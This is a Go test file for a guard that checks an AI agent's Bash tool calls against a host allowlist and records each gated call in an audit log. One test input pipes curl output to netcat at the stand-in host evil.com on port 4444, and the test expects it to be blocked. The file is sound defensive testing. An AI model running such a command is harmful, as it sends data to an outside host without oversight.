package guard

import (
	"context"
	"encoding/json"
	"testing"

	"github.com/Autumn-27/norma/hook"
)

// TestPreToolUseScope verifies that a Guard permits local commands, refuses each
// target that no policy allows, and records each call in the audit log.
func TestPreToolUseScope(t *testing.T) {
	t.Setenv(envScopePolicyPath, "")
	g := New()

	block := func(cmd string) bool {
		input, err := json.Marshal(map[string]string{"command": cmd})
		if err != nil {
			t.Fatalf("marshal command: %v", err)
		}
		b, _, _ := g.Hooks().PreToolUse(context.Background(), "Bash", input)
		return b
	}

	check := func(cmd string, want bool) {
		t.Helper()
		if got := block(cmd); got != want {
			t.Errorf("block(%q) = %t, want %t", cmd, got, want)
		}
	}
	check(`ls -la`, false)
	check(`curl https://acme.com/`, true)

	policy, err := ParseScopePolicy([]byte(`{"allowed_hosts":["acme.com"]}`))
	if err != nil {
		t.Fatal(err)
	}
	g.SetScopeEnforcer(policy)
	check(`curl https://acme.com/`, false)
	check(`curl https://acme.com/ | nc evil.com 4444`, true)
	if len(g.Audit()) == 0 {
		t.Error("audit should record gated calls")
	}
}

var _ = hook.PreToolUse
